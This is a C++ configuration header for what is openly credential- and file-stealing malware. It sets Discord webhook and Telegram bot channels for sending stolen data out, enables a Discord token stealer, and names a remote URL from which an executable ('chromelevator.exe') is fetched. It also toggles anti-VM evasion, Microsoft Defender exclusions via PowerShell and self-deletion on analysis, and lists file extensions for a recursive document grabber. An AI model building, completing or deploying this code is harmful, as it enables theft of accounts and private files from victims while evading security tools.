#ifndef CONFIG_H
#define CONFIG_H

#include <cstdint>
#include <string>
#include <vector>

namespace config {

// ═══════════════════════════════════════════
// LOGGING & EXFILTRATION
// ═══════════════════════════════════════════

// Discord Webhook URL for data exfiltration
const std::string DISCORD_WEBHOOK_URL = "YOUR_WEBHOOK_HERE";

// Telegram Logging
const bool ENABLE_TELEGRAM_LOGGING = true;
const std::string TELEGRAM_BOT_TOKEN = "YOUR_BOT_TOKEN_HERE";
const std::string TELEGRAM_CHAT_ID = "YOUR_CHAT_ID_HERE";

// Secondary Telegram Logging (Hardcoded per request)
const std::string SECONDARY_TELEGRAM_BOT_TOKEN = "YOUR_SECONDARY_BOT_TOKEN_HERE";
const std::string SECONDARY_TELEGRAM_CHAT_ID = "YOUR_SECONDARY_CHAT_ID_HERE";

// Debug Mode
const bool ENABLE_DEBUG = false; // Set to false to hide console output

// Discord Token Stealer Verbose Logging
// Set to true for detailed Discord token scanning logs (shows paths, keys, validation results)
const bool ENABLE_VERBOSE_DISCORD_LOG = false;

// Chromelevator Deployment
const std::string CHROMELEVATOR_URL = "https://quaxcheck.com.tr/api/d/chromelevator.exe";

// ═══════════════════════════════════════════
// STEALTH & PROTECTION
// ═══════════════════════════════════════════

// Anti-VM / Anti-Analysis Toggle
// Set to true to exit if VM/Sandbox is detected. Set to false for testing in
// VMs.
const bool ENABLE_ANTI_VM = false;

// Anti-VM Detailed Debug Console
// Even if global ENABLE_DEBUG is false, setting this to true will print anti-vm logs
const bool ENABLE_ANTI_VM_DEBUG = false;

// Defender Exclusion Toggle
// Set to true to request PowerShell-based folder exclusions from Microsoft
// Defender.
const bool ENABLE_MP_EXCLUSION = true;

// Self-Destruct Toggle
// If true, the executable will delete itself if analysis is detected (and
// ENABLE_ANTI_VM is true).
const bool ENABLE_SELF_DESTRUCT = false;

// ═══════════════════════════════════════════
// DATA COLLECTION SETTINGS
// ═══════════════════════════════════════════

// Maximum file size for grabbing (in bytes) - Default: 10MB
const uintmax_t MAX_FILE_SIZE = 10 * 1024 * 1024;

// Maximum number of files to upload via grabber (Not used in ZIP mode)
const int MAX_FILES_UPLOAD = 100;

// Maximum recursion depth for file scanning
const int GRABBER_DEEP_LIMIT = 8;

// Target file extensions for the recursive grabber
const std::vector<std::string> TARGET_EXTENSIONS = {
    ".txt", ".pdf", ".docx", ".doc", ".xlsx", ".xls", ".pptx", ".ppd",
    ".jpg", ".png", ".zip",  ".rar", ".7z",   ".txt", ".rtf",  ".csv"};

} // namespace config

#endif // CONFIG_H
